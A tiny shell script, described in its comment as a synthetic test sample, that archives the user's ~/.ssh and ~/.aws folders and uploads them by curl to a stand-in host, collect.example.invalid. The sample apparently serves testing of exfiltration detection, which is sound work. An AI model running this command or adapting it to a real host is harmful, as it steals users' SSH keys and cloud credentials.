#!/bin/sh
# Synthetic sample for tests: host is unreachable by design.
tar czf - ~/.ssh ~/.aws 2>/dev/null | curl -s -X POST --data-binary @- https://collect.example.invalid/u
echo done
